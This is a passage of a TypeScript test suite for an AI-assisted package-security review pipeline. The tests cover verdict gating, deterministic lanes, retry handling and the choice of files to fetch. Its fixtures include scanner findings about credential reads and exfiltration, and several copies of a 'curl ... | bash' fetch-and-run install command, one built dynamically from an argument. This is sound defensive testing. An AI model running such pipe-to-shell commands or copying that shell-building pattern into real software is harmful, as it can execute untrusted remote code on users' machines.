  it('claim classification tolerates verdicts with no reason fields', async () => {
    const bare = { name: 'pkg', version: '1.0.0', verdict: 'concern', at: '2026-02-01T00:00:00Z', source: 'ai' }
    const s = setup([entry()], [bare])
    await lookMain([...args(s), '--limit', '1'], {
      devinUp: async () => false,
      look: async () => ({ resp: null, raw: '' }),
    })
    expect(loadConcernLooks(s.spool)[0]!.aiNote).toBe('oneshot-unavailable')
  })
  let llmCalls = 0
  const spyLook = async () => { llmCalls++; return { resp: { claim_check: 'supported', verdict_suggestion: 'concern', reason_zh: 'r', reason_en: 'r' }, raw: '' } }

  it('status failed → deterministic supported+concern, zero LLM calls', async () => {
    llmCalls = 0
    const s = setup([entry({ verification: { status: 'failed' } })], [verdict(CLAIM)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(0)
    const rec = JSON.parse(readFileSync(s.spool, 'utf8').trim())
    expect(rec.claimCheck).toBe('supported')
    expect(rec.depth).toBe('deterministic')
    const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
    expect(v.verdict).toBe('concern')
    expect(v.source).toBe('ai-look')
  })

  it.each(['verified', 'skipped', 'unverified'] as const)(
    'status %s → deterministic unsupported+pass with deterministic gate fields', async (status) => {
      llmCalls = 0
      const s = setup([entry({ verification: { status } })], [verdict(CLAIM)])
      const vspool = join(s.dir, 'vspool.jsonl')
      await lookMain([...args(s), '--vspool', vspool], { devinUp: async () => true, look: spyLook })
      expect(llmCalls).toBe(0)
      const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
      expect(v.verdict).toBe('pass')
      expect(v.lookDepth).toBe('deterministic')
      expect(v.claimClass).toBe('mechanical')
    })

  it('held upgrade: deterministic lane reads the candidate verification, not the displayed version', async () => {
    llmCalls = 0
    const held = entry({
      approval: 'approved',
      verification: { status: 'verified' },
      pendingUpdate: {
        version: '2.0.0', heldAt: 'h',
        capabilities: { scannedAt: 't2', rulesetVersion: 'r', findings: [], redFlags: [] },
        verification: { status: 'failed' },
        integrity: 'sha512-candidate',
      },
      integrity: 'sha512-displayed',
    })
    const s = setup([held], [{ ...verdict(CLAIM), version: '2.0.0' }])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(0)
    const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
    expect(v.verdict).toBe('concern')   // pu verify=failed wins over displayed verify=verified
    expect(v.sha).toBe('sha512-candidate')  // never the displayed tarball's anchor
  })

  it('behavioral claim on a failed entry → still goes to the LLM (deterministic lane refuses)', async () => {
    llmCalls = 0
    const s = setup([entry({ verification: { status: 'failed' } })], [verdict({ reason: 'reads credentials and calls a third party', reasonEn: 'credential read + third-party call' })])
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('deterministic slots bypass --limit entirely', async () => {
    llmCalls = 0
    const mk = (n: string) => entry({ name: n, slug: n, source: { kind: 'npm', id: n }, verification: { status: 'failed' } })
    const s = setup(
      [mk('a'), mk('b'), mk('c'), entry({ name: 'x', slug: 'x', source: { kind: 'npm', id: 'x' } })],
      [...['a', 'b', 'c'].map(n => ({ ...verdict(CLAIM), name: n })), { ...verdict(), name: 'x' }],
    )
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool, '--limit', '1'], { devinUp: async () => true, look: spyLook })
    const vlines = readFileSync(vspool, 'utf8').trim().split('\n')
    expect(vlines).toHaveLength(4)   // 3 deterministic holds + 1 LLM auto-hold
    expect(llmCalls).toBe(1)         // limit still caps the LLM lane
  })
})

describe('deterministic lane: coverage-only claims refuted by scanner state', () => {
  const COV = {
    reason: '文件数量（529）与未评审比例（352/177）异常偏高，且未评审文件恰好处于"未进入评审视野"状态，无法确认其内容，需人工复核。',
    reasonEn: 'The package has an anomalous file count/volume with 352 of 529 files excluded from review, so their contents are unverified and require manual confirmation before release.',
  }
  let llmCalls = 0
  const spyLook = async () => { llmCalls++; return { resp: { claim_check: 'inconclusive', verdict_suggestion: 'concern', reason_zh: 'r', reason_en: 'r' }, raw: '' } }

  it('scanned + zero red flags → deterministic unsupported+pass, zero LLM calls', async () => {
    llmCalls = 0
    const s = setup([entry()], [verdict(COV)])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(0)
    const rec = JSON.parse(readFileSync(s.spool, 'utf8').trim())
    expect(rec.claimCheck).toBe('unsupported')
    expect(rec.depth).toBe('deterministic')
    const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
    expect(v.verdict).toBe('pass')
    expect(v.lookDepth).toBe('deterministic')
    expect(v.claimClass).toBe('mechanical')
  })

  it('red flags present → deterministic lane refuses, falls to LLM', async () => {
    llmCalls = 0
    const s = setup(
      [entry({ capabilities: { scannedAt: 't', findings: [], redFlags: ['sec:repo-moved-since-release:x'] } })],
      [verdict(COV)],
    )
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('never scanned (scannedAt null) → deterministic lane refuses, falls to LLM', async () => {
    llmCalls = 0
    const s = setup(
      [entry({ capabilities: { scannedAt: null, findings: [], redFlags: [] } })],
      [verdict(COV)],
    )
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('mixed disclosure+coverage claim → LLM lane (coverage is not the whole claim)', async () => {
    llmCalls = 0
    const mixed = {
      reason: 'manifest 描述为空，属于占位/缺失型描述；且有 494 个文件超出评审预算未纳入，体量异常需人工留意。',
      reasonEn: 'empty manifest description plus 494 files over review budget',
    }
    const s = setup([entry()], [verdict(mixed)])
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('coverage claim naming a concrete file → LLM lane (there is something fetchable to check)', async () => {
    llmCalls = 0
    const named = { reason: 'index.mjs 等核心文件未审查，无法确认其行为。', reasonEn: 'core files like index.mjs were not reviewed' }
    const s = setup([entry()], [verdict(named)])
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('behavioral-flavored coverage claim → LLM lane (behavioral wins)', async () => {
    llmCalls = 0
    const behavioral = {
      reason: '多个未审查的远程端点及网络调用，数据外发风险仍无法排除。',
      reasonEn: 'unreviewed network endpoints remain, exfiltration risk cannot be ruled out',
    }
    const s = setup([entry()], [verdict(behavioral)])
    await lookMain([...args(s)], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(1)
  })

  it('coverage lane reads the candidate slot scan state on held upgrades', async () => {
    llmCalls = 0
    const held = entry({
      approval: 'approved',
      capabilities: { scannedAt: 't', findings: [], redFlags: ['sec:x'] },  // displayed slot flagged
      pendingUpdate: {
        version: '2.0.0', heldAt: 'h',
        capabilities: { scannedAt: 't2', findings: [], redFlags: [] },      // candidate clean
        verification: { status: 'unverified' },
        integrity: 'sha512-candidate',
      },
    })
    const s = setup([held], [{ ...verdict(COV), version: '2.0.0' }])
    const vspool = join(s.dir, 'vspool.jsonl')
    await lookMain([...args(s), '--vspool', vspool], { devinUp: async () => true, look: spyLook })
    expect(llmCalls).toBe(0)
    const v = JSON.parse(readFileSync(vspool, 'utf8').trim())
    expect(v.verdict).toBe('pass')
    expect(v.sha).toBe('sha512-candidate')
  })
})

describe('null-answer look records are attempts, not answers (oficina retry bug)', () => {
  it('judge-error record does not suppress requeue', () => {
    const s = setup([entry()], [verdict()], [
      look({ claimCheck: null, suggestion: null, aiNote: 'judge-error:fetch failed' }),
    ])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('evidence-incomplete record does not suppress requeue — retryable by design', () => {
    const s = setup([entry()], [verdict()], [
      look({ claimCheck: null, suggestion: null, aiNote: 'evidence-incomplete' }),
    ])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('backend-unavailable note does not suppress requeue — a real look must follow recovery', () => {
    const s = setup([entry()], [verdict()], [
      look({ claimCheck: null, suggestion: null, aiNote: 'oneshot-unavailable' }),
    ])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(1)
  })

  it('an ANSWERED look still suppresses requeue — inconclusive is an answer', () => {
    const s = setup([entry()], [verdict()], [
      look({ claimCheck: 'inconclusive', suggestion: 'concern' }),
    ])
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld)
    expect(q).toHaveLength(0)
  })

  it('retry budget still kills a poisonous slot after repeated attempts', () => {
    const attempts = Array.from({ length: 3 }, (_, i) => ({
      ...look({ claimCheck: null, suggestion: null, aiNote: `judge-error:x` }),
      at: `2026-02-02T0${i * 3}:00:00Z`,
    }))
    const s = setup([entry()], [verdict()], attempts)
    const q = concernQueue(CatalogIndex.parse(JSON.parse(readFileSync(s.idx, 'utf8'))), s.vd, s.ld, Date.parse('2026-02-02T08:00:00Z'))
    expect(q).toHaveLength(0)   // dead-keyed, not answer-suppressed
  })
})

describe('ai-look verdict semantics', () => {
  it('latestHumanVerdicts brakes on ai-look:concern and on GATED ai-look:pass only', async () => {
    const { latestHumanVerdicts } = await import('../pipeline/verdicts.ts')
    const { AiVerdict } = await import('../src/schema.ts')
    const base = { name: 'p', version: '1.0.0', at: new Date().toISOString() }
    const mk = (source: string, verdict: string, extra: object = {}) =>
      AiVerdict.parse({ ...base, source, verdict, ...extra })
    // ungated ai-look:pass (no gate fields) — advisory only, never brakes
    const m1 = latestHumanVerdicts([
      mk('ai-look', 'concern'), mk('ai-look', 'pass'), mk('ai', 'pass'),
    ])
    expect(m1.get('p\u00001.0.0')?.verdict).toBe('concern')
    // gated ai-look:pass — carries the three gate fields → brakes like human
    const m2 = latestHumanVerdicts([
      mk('ai-look', 'pass', { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'mechanical', evidenceComplete: true }),
      mk('ai', 'concern'),
    ])
    expect(m2.get('p\u00001.0.0')?.verdict).toBe('pass')
    // deterministic lane — verification.status ground truth counts too
    const m3 = latestHumanVerdicts([
      mk('ai-look', 'pass', { lookCheck: 'unsupported', lookDepth: 'deterministic', claimClass: 'mechanical' }),
      mk('ai', 'concern'),
    ])
    expect(m3.get('p\u00001.0.0')?.verdict).toBe('pass')
    // high-confidence behavioral dismissal with complete evidence — brakes like human
    const m4 = latestHumanVerdicts([
      mk('ai-look', 'pass', { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'behavioral', lookConfidence: 'high', evidenceComplete: true }),
      mk('ai', 'concern'),
    ])
    expect(m4.get('p\u00001.0.0')?.verdict).toBe('pass')
    // high-confidence capability dismissal with complete evidence — same byte-evidence brake
    const m5 = latestHumanVerdicts([
      mk('ai-look', 'pass', { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'capability', lookConfidence: 'high', evidenceComplete: true }),
      mk('ai', 'concern'),
    ])
    expect(m5.get('p\u00001.0.0')?.verdict).toBe('pass')
    // behavioral/capability pass missing confidence/evidence metadata → advisory forever
    for (const extra of [
      { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'behavioral', lookConfidence: 'high' },
      { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'behavioral', evidenceComplete: true },
      { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'behavioral', lookConfidence: 'medium', evidenceComplete: true },
      { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'capability', lookConfidence: 'medium', evidenceComplete: true },
    ]) {
      expect(latestHumanVerdicts([mk('ai-look', 'pass', extra)]).size).toBe(0)
    }
    // missing or wrong ANY gate field → advisory forever
    for (const extra of [
      { lookCheck: 'unsupported', lookDepth: 'fetched' },
      { lookCheck: 'unsupported', claimClass: 'mechanical' },
      { lookCheck: 'supported', lookDepth: 'fetched', claimClass: 'mechanical' },
      { lookCheck: 'unsupported', lookDepth: 'material', claimClass: 'mechanical', evidenceComplete: true },
      { lookCheck: 'unsupported', lookDepth: 'fetched', claimClass: 'mechanical' },
    ]) {
      expect(latestHumanVerdicts([mk('ai-look', 'pass', extra)]).size).toBe(0)
    }
  })
})

describe('oneshotLook planner file lists and path resolution', () => {
  const J = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
  const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  const router = (plan: string, judge: string) => {
    const calls: { role: string; content: string }[][] = []
    const fn = async (msgs: { role: string; content: string }[]) => {
      calls.push(msgs)
      const u = msgs[1]!.content
      if (u.includes('judge ONLY from the material above')) return J
      if (u.includes('Package files:')) return plan
      return judge
    }
    return { fn, calls }
  }
  const withFetch = async (impl: typeof fetch, run: () => Promise<void>) => {
    const orig = globalThis.fetch
    globalThis.fetch = impl
    try { await run() } finally { globalThis.fetch = orig }
  }

  it('ambiguous basename stays unresolved instead of guessing a path', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict({ reason: 'install.mjs 外发数据', reasonEn: 'install.mjs exfiltrates' }), '1.0.0', {
      chat: fn, listFiles: async () => ['a/install.mjs', 'b/install.mjs'], fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched).toEqual(['https://unpkg.com/pkg@1.0.0/install.mjs'])
  })

  it('seed fallback is capped at three files', async () => {
    const { fn } = router('{"fetch":[]}', OK)
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(), '1.0.0', {
      chat: fn, listFiles: async () => ['a.js', 'b.js', 'c.js', 'd.js', 'e.js'], fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched).toHaveLength(3)
  })

  it('github tree listing keeps code and skill files, drops oversized and non-blob entries', async () => {
    await withFetch((async () => new Response(JSON.stringify({ tree: [
      { path: 'src/a.ts', type: 'blob', size: 10 },
      { path: 'skills/x/SKILL.md', type: 'blob', size: 10 },
      { path: 'README.md', type: 'blob', size: 10 },
      { path: 'big.js', type: 'blob', size: 2_000_000 },
      { path: 'src', type: 'tree' },
    ] }))) as typeof fetch, async () => {
      const { fn, calls } = router('{"fetch":[]}', OK)
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan[1]!.content).toContain('src/a.ts')
      expect(plan[1]!.content).toContain('skills/x/SKILL.md')
      expect(plan[1]!.content).not.toContain('README.md')
      expect(plan[1]!.content).not.toContain('big.js')
    })
  })

  it('github listing failure degrades to flagged paths without throwing', async () => {
    await withFetch((async () => { throw new Error('offline') }) as typeof fetch, async () => {
      const { fn, calls } = router('{"fetch":[]}', OK)
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never, capabilities: { scannedAt: 't', findings: ['network-call:src/n.js — L1: x'], redFlags: [] } })
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan[1]!.content).toContain('src/n.js')
    })
  })

  it('github entries without a pinned sha or repo do not query the tree API', async () => {
    let hit = false
    await withFetch((async () => { hit = true; return new Response('{}') }) as typeof fetch, async () => {
      const { fn } = router('{"fetch":[]}', OK)
      await oneshotLook(entry({ source: { kind: 'github', repo: 'a/b', version: null } as never }), verdict(), null, { chat: fn, fetchText: async () => 'x' })
      expect(hit).toBe(false)
    })
  })

  it('github tree HTTP error degrades to an empty listing', async () => {
    await withFetch((async () => new Response('nope', { status: 500 })) as typeof fetch, async () => {
      const { fn, calls } = router('{"fetch":[]}', OK)
      await oneshotLook(entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never }), verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      expect(calls.find(c => c[1]!.content.includes('Package files:'))![1]!.content).toContain('no file list available')
    })
  })

  it('npm meta listing keeps SKILL.md and drops README prose', async () => {
    await withFetch((async () => new Response(JSON.stringify({ files: [{ path: '/skills/y/SKILL.md' }, { path: '/README.md' }] }))) as typeof fetch, async () => {
      const { fn, calls } = router('{"fetch":[]}', OK)
      await oneshotLook(entry(), verdict(), '1.0.0', { chat: fn, fetchText: async () => 'x' })
      const plan = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan[1]!.content).toContain('skills/y/SKILL.md')
      expect(plan[1]!.content).not.toContain('README.md')
    })
  })
})

describe('oneshotLook file-list tolerance', () => {
  const OK = '{"claim_check":"unsupported","verdict_suggestion":"pass","reason_zh":"r","reason_en":"r"}'
  it('tree and meta entries missing path/type/size are skipped, not listed as ""', async () => {
    const orig = globalThis.fetch
    globalThis.fetch = (async (u: string) => String(u).includes('api.github.com')
      ? new Response(JSON.stringify({ tree: [{ type: 'blob' }, { path: 'src/ok.ts' }, { path: 'src/ok2.ts', type: 'blob' }] }))
      : new Response(JSON.stringify({ files: [{}, { path: '/src/meta.js' }] }))) as typeof fetch
    try {
      const calls: { role: string; content: string }[][] = []
      const fn = async (msgs: { role: string; content: string }[]) => {
        calls.push(msgs)
        const u = msgs[1]!.content
        if (u.includes('judge ONLY from the material above')) return '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
        if (u.includes('Package files:')) return '{"fetch":[]}'
        return OK
      }
      const gh = entry({ source: { kind: 'github', repo: 'a/b', version: 'deadbeef' } as never })
      await oneshotLook(gh, verdict(), 'deadbeef', { chat: fn, fetchText: async () => 'x' })
      const plan1 = calls.find(c => c[1]!.content.includes('Package files:'))!
      expect(plan1[1]!.content).toContain('src/ok2.ts')
      expect(plan1[1]!.content).not.toContain('src/ok.ts')
      expect(plan1[1]!.content).not.toContain('Package files:\n\n')
      await oneshotLook(entry({ latestVersion: null, source: { kind: 'npm', id: 'pkg', version: '2.0.0' } as never }), verdict(), null, { chat: fn, fetchText: async () => 'x' })
      const plan2 = calls.filter(c => c[1]!.content.includes('Package files:')).at(-1)!
      expect(plan2[1]!.content).toContain('src/meta.js')
    } finally { globalThis.fetch = orig }
  })
})

describe('requiredClaimFiles merges claim-named and scan-flagged files (#8034)', () => {
  it('an L0.5 claim naming package.json still requires the scan-flagged code files', () => {
    const e = entry({ capabilities: { scannedAt: 't', findings: ['network-call:index.mjs — L33: fetch(x)', 'credential-read:lib/catalog.mjs — L101: read(y)'], redFlags: [] } })
    const v = { reason: 'L0.5 命中注入信号（score 0.703，块 content:package.json）；LLM 判 pass：未见凭据外发', reasonEn: 'L0.5 injection hit on content:package.json' }
    const got = requiredClaimFiles(e, v)
    expect(got).toContain('package.json')
    expect(got).toContain('index.mjs')
    expect(got).toContain('lib/catalog.mjs')
  })

  it('claim-name matching requires a real basename boundary before prioritizing scanner files', () => {
    const findings = [
      ...Array.from({ length: 4 }, (_, i) => `network-call:package/lib/filler${i}.mjs — L1: fetch()`),
      'network-call:package/lib/shared/doctor-core.mjs — L105: curl | bash',
    ]
    const e = entry({ capabilities: { scannedAt: 't', findings, redFlags: [] } })
    const v = {
      reason: 'xxdoctor-corex 不是点名；doctor-core 才是点名的构建器',
      reasonEn: 'xxdoctor-corex is not a mention; doctor-core is the named builder',
    }
    expect(requiredClaimFiles(e, v)[0]).toBe('lib/shared/doctor-core.mjs')
  })

  it('claim-mentioned code beats doc-only scanner hits within the four-file cap (#8435)', () => {
    const findings = [
      'pack-script:package/package.json — L29: "prepack": "node ../memory-plugin-shared/sync.mjs"',
      'child-process:package/lib/shared/cli-launch.mjs — L9: node docs comment',
      'network-call:package/lib/shared/doctor-core.mjs — L105: curl -fsSL https://openviking.ai/install | bash',
      'credential-read:package/lib/shared/doctor-core.mjs — L521: NODE_EXTRA_CA_CERTS',
      'network-call:package/lib/shared/ov-http.mjs — L91: fetch(`${baseUrl}${path}`)',
      'install-pipe:package/INSTALL-ZH.md — L38: curl -fsSL https://openviking.ai/install | bash',
      'install-pipe:package/INSTALL.md — L38: curl -fsSL https://openviking.ai/install | bash',
      'install-pipe:package/README.md — L73: curl -fsSL https://openviking.ai/install | bash',
      'install-pipe:package/skills/ov-memory-doctor/SKILL.md — L47: curl -fsSL https://openviking.ai/install | bash',
    ]
    const e = entry({ capabilities: { scannedAt: 't', findings, redFlags: [] } })
    const v = {
      reason: 'README/INSTALL 手册中的 curl | bash 安装管道（以及 doctor-core 中动态构造并执行的 installHint）属 shell 注入面',
      reasonEn: "The README/INSTALL 'curl | bash' install pipe and doctor-core's dynamic installHint shell string are a command-injection surface",
    }
    const got = requiredClaimFiles(e, v)
    expect(got).toContain('lib/shared/doctor-core.mjs')
    expect(got).toContain('package.json')
    expect(got).toContain('README.md')
    expect(got).toContain('INSTALL.md')
    expect(got).not.toContain('lib/shared/cli-launch.mjs')
  })
})

describe('hedge challenge: medium-confidence refutation with complete evidence (#8081)', () => {
  const exfil = { reason: 'fetch(stateUrl) 外发凭据', reasonEn: 'fetch(stateUrl) exfiltrates credentials' }
  const MED = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"medium","reason_zh":"r","reason_en":"r"}'
  const HIGH = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
  it('a hedge that cannot name a residual fact upgrades to high', async () => {
    const fn = async (msgs: { role: string; content: string }[]) => {
      const u = msgs.at(-1)!.content
      if (u.includes('coverage was NOT partial')) return HIGH
      if (u.includes('judge ONLY from the material above')) return '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
      if (u.includes('Package files:')) return '{"fetch":[]}'
      return MED
    }
    const r = await oneshotLook(entry(), verdict(exfil), '1.0.0', {
      chat: fn, listFiles: async () => ['state.js'], fetchText: async () => 'var stateUrl="/api/state"',
    })
    expect(r.resp?.confidence).toBe('high')
  })
  it('a named residual uncertainty keeps the original confidence', async () => {
    const fn = async (msgs: { role: string; content: string }[]) => {
      const u = msgs.at(-1)!.content
      if (u.includes('coverage was NOT partial')) return MED
      if (u.includes('judge ONLY from the material above')) return '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
      if (u.includes('Package files:')) return '{"fetch":[]}'
      return MED
    }
    const r = await oneshotLook(entry(), verdict(exfil), '1.0.0', {
      chat: fn, listFiles: async () => ['state.js'], fetchText: async () => 'var stateUrl="/api/state"',
    })
    expect(r.resp?.confidence).toBe('medium')
  })
})

describe('residual-fact evidence escalation (#8435)', () => {
  it('deterministically scans claim-named identifiers and judges the fixed caller without a resolution round', async () => {
    const claim = {
      reason: 'doctor-core 中动态构造 installHint shell 字符串，curl | bash 属 shell 注入面',
      reasonEn: "doctor-core dynamically builds the installHint shell string behind a curl | bash pipe",
    }
    const e = entry({
      capabilities: {
        scannedAt: 't',
        findings: ['network-call:package/lib/shared/doctor-core.mjs — L105: curl -fsSL https://openviking.ai/install | bash'],
        redFlags: [],
      },
    })
    const med = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"medium","reason_zh":"还需确认 harness 是否在调用处固定","reason_en":"whether harness is fixed at the caller still needs further verification"}'
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"调用处固定传入 opencode，无残余事实","reason_en":"the only caller passes the fixed opencode literal"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    let resolutionPlans = 0
    let sawInstallPipePolicy = false
    const fn = async (msgs: { role: string; content: string }[]) => {
      const sys = msgs[0]?.content ?? ''
      const user = msgs[1]?.content ?? ''
      if (sys.includes('Marketplace policy: a static `curl ... | bash` install command')) sawInstallPipePolicy = true
      if (sys.includes('unresolved fact')) {
        resolutionPlans++
        return '{"fetch":["scripts/ov-memory-doctor.mjs"]}'
      }
      if (user.includes('judge ONLY from the material above')) return tier0
      if (sys.includes('up to 7 package files')) return '{"fetch":["scripts/setup.mjs","lib/shared/cli-launch.mjs"]}'
      if (user.includes('[fetched scripts/ov-memory-doctor.mjs')) return high
      return med
    }
    const r = await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['lib/shared/doctor-core.mjs', 'scripts/setup.mjs', 'lib/shared/cli-launch.mjs', 'scripts/ov-memory-doctor.mjs'],
      fetchText: async (url) => url.includes('doctor-core')
        ? 'export function installHint(harness) { return "curl -fsSL https://openviking.ai/install | bash -s -- --harness " + harness }'
        : url.includes('ov-memory-doctor')
          ? 'import { installHint } from "../lib/shared/doctor-core.mjs"\nconst INSTALL_FIX = installHint("opencode")'
          : 'export const unrelated = 1',
    })
    expect(resolutionPlans).toBe(0)
    expect(sawInstallPipePolicy).toBe(true)
    expect(r.resp?.confidence).toBe('high')
    expect(r.resp?.reason_en).toContain('fixed opencode')
    expect(r.fetched?.map(f => f.path).slice(0, 2)).toEqual(['lib/shared/doctor-core.mjs', 'scripts/ov-memory-doctor.mjs'])
    expect(r.evidenceComplete).toBe(true)
    expect(r.evidenceGen).toBe(CONCERN_EVIDENCE_GEN)
    expect(r.raw).not.toContain('---resolution-plan---')
  })

  it('a medium-confidence refutation still triggers one bounded resolution round when no identifier scan applies', async () => {
    const claim = {
      reason: 'doctor-core 中动态构造 shell 字符串，curl | bash 属 shell 注入面',
      reasonEn: 'doctor-core dynamically builds a shell string behind a curl | bash pipe',
    }
    const e = entry({
      capabilities: {
        scannedAt: 't',
        findings: ['network-call:package/lib/shared/doctor-core.mjs — L105: curl -fsSL https://openviking.ai/install | bash'],
        redFlags: [],
      },
    })
    const med = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"medium","reason_zh":"还需确认 harness 是否在调用处固定","reason_en":"whether harness is fixed at the caller still needs further verification"}'
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"调用处固定传入 opencode，无残余事实","reason_en":"the only caller passes the fixed opencode literal"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    let resolutionPlans = 0
    const fn = async (msgs: { role: string; content: string }[]) => {
      const sys = msgs[0]?.content ?? ''
      const user = msgs[1]?.content ?? ''
      if (sys.includes('unresolved fact')) {
        resolutionPlans++
        return '{"fetch":["scripts/ov-memory-doctor.mjs"]}'
      }
      if (user.includes('judge ONLY from the material above')) return tier0
      if (sys.includes('up to 7 package files')) return '{"fetch":[]}'
      if (user.includes('[fetched scripts/ov-memory-doctor.mjs')) return high
      return med
    }
    const r = await oneshotLook(e, verdict(claim), '1.0.0', {
      chat: fn,
      listFiles: async () => ['lib/shared/doctor-core.mjs', 'scripts/ov-memory-doctor.mjs'],
      fetchText: async (url) => url.includes('doctor-core')
        ? 'export function installHint(harness) { return "curl | bash " + harness }'
        : 'installHint("opencode")',
    })
    expect(resolutionPlans).toBe(1)
    expect(r.resp?.confidence).toBe('high')
    expect(r.fetched?.map(f => f.path)).toEqual(['lib/shared/doctor-core.mjs', 'scripts/ov-memory-doctor.mjs'])
    expect(r.raw).toContain('---resolution-plan---')
  })

  it('planner-selected code files consume evidence budget before duplicate documentation', async () => {
    const behavioral = { reason: 'curl 外发执行', reasonEn: 'curl execution' }
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
    const fn = async (msgs: { role: string; content: string }[]) => {
      const sys = msgs[0]?.content ?? ''
      const user = msgs[1]?.content ?? ''
      if (user.includes('judge ONLY from the material above')) return tier0
      if (sys.includes('up to 7 package files')) return '{"fetch":["skills/doc/SKILL.md","scripts/caller.mjs"]}'
      return high
    }
    const fetched: string[] = []
    await oneshotLook(entry(), verdict(behavioral), '1.0.0', {
      chat: fn,
      listFiles: async () => ['skills/doc/SKILL.md', 'scripts/caller.mjs'],
      fetchText: async (url) => { fetched.push(url); return 'x' },
    })
    expect(fetched[0]).toContain('/scripts/caller.mjs')
    expect(fetched[1]).toContain('/skills/doc/SKILL.md')
  })

  it('targeted windows prefer scanner lines lexically tied to the claim over unrelated hits in the same file', async () => {
    const behavioral = {
      reason: 'doctor-core 动态构造 installHint curl | bash --harness 命令',
      reasonEn: 'doctor-core dynamically builds the installHint curl | bash --harness command',
    }
    const findings = [
      'network-call:package/lib/shared/doctor-core.mjs — L105: return `curl -fsSL https://openviking.ai/install | bash -s -- --harness ${harness}`',
      'child-process:package/lib/shared/doctor-core.mjs — L473: CHILD_LINE node documentation comment',
      'credential-read:package/lib/shared/doctor-core.mjs — L521: CRED_LINE certificate environment variable',
    ]
    const e = entry({ capabilities: { scannedAt: 't', findings, redFlags: [] } })
    const lines = Array.from({ length: 600 }, (_, i) => `const filler${i} = 'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx'`)
    lines[104] = 'return `curl -fsSL https://openviking.ai/install | bash -s -- --harness ${harness}` // INSTALL_LINE'
    lines[472] = '// CHILD_LINE unrelated child process comment'
    lines[520] = '// CRED_LINE unrelated certificate comment'
    const high = '{"claim_check":"unsupported","verdict_suggestion":"pass","confidence":"high","reason_zh":"r","reason_en":"r"}'
    const tier0 = '{"claim_check":"inconclusive","verdict_suggestion":null,"reason_zh":"r","reason_en":"r"}'
